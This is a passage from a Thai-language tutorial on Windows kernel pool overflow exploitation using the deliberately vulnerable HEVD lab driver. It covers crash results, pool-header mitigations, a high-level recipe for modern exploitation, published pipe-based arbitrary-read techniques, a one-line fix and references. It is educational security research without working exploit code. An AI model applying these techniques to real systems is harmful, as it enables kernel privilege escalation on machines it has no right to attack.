## สรุปความเสียหาย

| รอบ | bugcheck | เกิดจาก |
|:---|:---|:---|
| 1 | `0x3B` `SYSTEM_SERVICE_EXCEPTION` | เขียนล้นไปทับของ `Driver` ตัวอื่น (ตายใน network stack ของ SSH) |
| 2, 3 | `0x139` `KERNEL_SECURITY_CHECK_FAILURE` | ทับ `Flink` / `Blink` ของ pipe แล้วตายตอนปิด handle |
| 4 | `0x50` `PAGE_FAULT_IN_NONPAGED_AREA` | อ่านเลยขอบ page |

# ทำไม Pool Overflow สมัยนี้ถึงยาก

ย้อนไปดูแผนผังของเพื่อนบ้านอีกรอบครับ ก่อนจะถึง field ที่น่าสนใจของ object ข้าง ๆ เราต้องเขียนทับของพวกนี้ **ให้ถูกต้อง** ทุกตัว

| ด่าน | อยู่ที่ | ทำไมเดาไม่ได้ |
|:---|:---|:---|
| `_HEAP_VS_CHUNK_HEADER` | หน้า chunk ของ VS allocator | XOR กับ key ลับของ Heap และ address ของตัวมันเอง ถ้าผิดจะตายตอน chunk นั้น หรือ ข้างเคียงถูก free |
| `_POOL_HEADER.ProcessBilled` | 8 byte หลังของ pool header | XOR ของ `_EPROCESS` เจ้าของ, cookie ลับ และ address ของ chunk ถ้าผิดจะตายตอน free |
| `_OBJECT_HEADER.TypeIndex` | ถ้าเพื่อนบ้านเป็น object ของ `Object Manager` | XOR กับ `ObHeaderCookie` และ address (บท Object Manager) |
| `LIST_ENTRY` | เกือบทุก struct ใน `Kernel` | ถูกตรวจก่อนถอดออกจาก list ผิดคือ `0x139` |

สมัย Windows 7 ไม่มีด่านพวกนี้เลยครับ exploit คลาสสิกเขียนทับ `TypeIndex` ของ object ข้าง ๆ เป็น `0` แล้ววาง `_OBJECT_TYPE` ปลอมไว้ที่ address `0` (สมัยนั้นยังขอ page ที่ `NULL` ได้) ทุกขั้นของท่านั้นถูกปิดไปหมดแล้ว

เพราะฉะนั้นแล้วสูตรของยุคนี้คือ

1. **ต้องมี leak ก่อน** เพื่ออ่าน header ที่เข้ารหัสไว้ของเพื่อนบ้าน แล้วเขียนค่าเดิมกลับไปตอนล้น
2. เลือกเพื่อนบ้านที่มี field **ข้อมูลล้วน ๆ** ให้แก้ (ขนาด, ตัวนับ, pointer ไปหาข้อมูล) ไม่ใช่ function pointer
3. เปลี่ยน field นั้นให้เป็น primitive ที่แรงขึ้น (อ่านเกิน → Arbitrary Read → Arbitrary Write)
4. **ซ่อมของที่ทำพัง** ก่อนที่ใครจะมาใช้มัน

และ ทุกขั้นต้องอยู่บนการจัด pool ที่แม่นพอ ซึ่งคือสิ่งที่เราฝึกวัดกันในบทนี้

# คนที่ทำสำเร็จ เขาทำยังไง

ส่วนนี้ **ไม่ใช่ผลการทดลองของผม** นะครับ เป็นสรุปจากงานที่เผยแพร่แล้ว เผื่อใครอยากไปต่อ

**ท่า pipe ของ *Scoop the Windows 10 pool!*** (Corentin Bayet และ Paul Fariello, 2020) ใช้เพื่อนบ้านตัวเดียวกับเราครับ `DataSize`, `EntryType` และ `Irp` ใน header ของ pipe เป็นข้อมูลล้วน ๆ ที่ `npfs.sys` เชื่อ

| เขียนทับ | ได้อะไร |
|:---|:---|
| `DataSize` ให้ใหญ่ขึ้น | `PeekNamedPipe` อ่านเลยออกไปนอก chunk = บัคอ่านที่เราสร้างเอง ใช้อ่าน header ของ chunk ถัด ๆ ไปได้ |
| `EntryType = 1` และ `Irp` ชี้ไปที่ `_IRP` ปลอมใน User space | `npfs.sys` จะอ่านข้อมูลจาก `Irp->AssociatedIrp.SystemBuffer` ซึ่งเรากำหนดเอง = **Arbitrary Read** |

paper เดียวกันยังเสนอท่าโจมตี `_POOL_HEADER` ตรง ๆ ผ่าน bit `CacheAligned` ของ `PoolType` ด้วย

**ของ `HEVD` เอง** `Driver` รุ่นที่เราใช้มี `IOCTL` อีกชุดชื่อ ARW Helper Object (สร้าง / ตั้งค่า / อ่าน / ลบ object ใน `NonPagedPoolNx` ที่มี pointer `Name` และ `Length`) ผมเห็น handler พวกนี้ตอน reverse และ เข้าใจว่ามันถูกใส่มาให้เป็น **เพื่อนบ้านสำหรับฝึก** : ถ้าเขียนล้นไปทับ pointer `Name` ของมันได้ คำสั่งอ่าน และ เขียนของมันก็กลายเป็น Arbitrary Read/Write ทันที ผม **ยังไม่ได้ลอง** เส้นทางนี้ครับ ถ้ามีเวลากลับมาทำต่อ นี่คือที่ที่ผมจะเริ่ม

# วิธีแก้

ฝั่งคนเขียน `Driver` แก้บรรทัดเดียวเหมือนเดิมครับ เทียบขนาดก่อน copy

```c
RtlCopyMemory(KernelBuffer, UserBuffer, sizeof(KernelBuffer));    // ไม่ใช่ Size ที่ User ส่งมา
```

หรือ ถ้าขนาดเปลี่ยนได้จริง ก็ต้องจอง buffer ตามขนาดนั้น และ ตรวจว่าการคำนวณขนาดไม่ overflow

# สรุป

- `Pool Overflow` คือ Heap Overflow ใน `Kernel` ตัวบัคง่าย แต่ pool เป็นของทั้งเครื่อง เขียนล้นไปโดนของผิดคือจอฟ้า
- `Pool Grooming` คือการ spray ของที่เราควบคุม (เช่น pipe) แล้วเจาะรู เพื่อให้ chunk ที่มีบัคไปอยู่ข้าง ๆ ของเรา บนเครื่อง Lab ทำได้ 12 จาก 12 รอบ
- allocator ไม่จำเป็นต้องคืนรูเดิมให้ ต้องวัดก่อน หลังอุ่นเครื่องด้วยการขอ และ คืนขนาดเดียวกันซ้ำ ๆ ถึงจะได้รูเดิมทุกครั้ง
- ขนาดต่างกันแค่ 8 byte (`0x1F0` กับ `0x1F8`) ก็ตกคนละกลุ่มของ allocator ได้ และ ทำให้บัคอ่านกับบัคเขียนใช้ร่วมกันไม่ได้
- header ของ pool, `ProcessBilled`, `TypeIndex` และ `LIST_ENTRY` ถูกเข้ารหัส หรือ ตรวจสอบ exploit สมัยนี้เลยต้องมี leak ก่อน และ ต้องซ่อมของที่ทำพัง

# อ้างอิง

- [Scoop the Windows 10 pool!](https://github.com/synacktiv/Windows-kernel-SegmentHeap-Aligned-Chunk-Confusion) ของ Corentin Bayet และ Paul Fariello (Synacktiv, SSTIC 2020) ที่มาของท่า pipe, Dynamic Lookaside และ ชื่อ field ของ header ใน pipe
- [Windows-Non-Paged-Pool-Overflow-Exploitation](https://github.com/vp777/Windows-Non-Paged-Pool-Overflow-Exploitation) ของ vp777
- [Exploit Development: Swimming In The (Kernel) Pool](https://connormcgarr.github.io/swimming-in-the-kernel-pool-part-1/) ของ Connor McGarr (ใช้ `HEVD` เหมือนกัน)
- [Bug Check 0x139 KERNEL_SECURITY_CHECK_FAILURE](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/bug-check-0x139--kernel-security-check-failure) และ [Bug Check 0x50 PAGE_FAULT_IN_NONPAGED_AREA](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/bug-check-0x50--page-fault-in-nonpaged-area) ใน Microsoft Learn

ประมาณนี้ครับ!
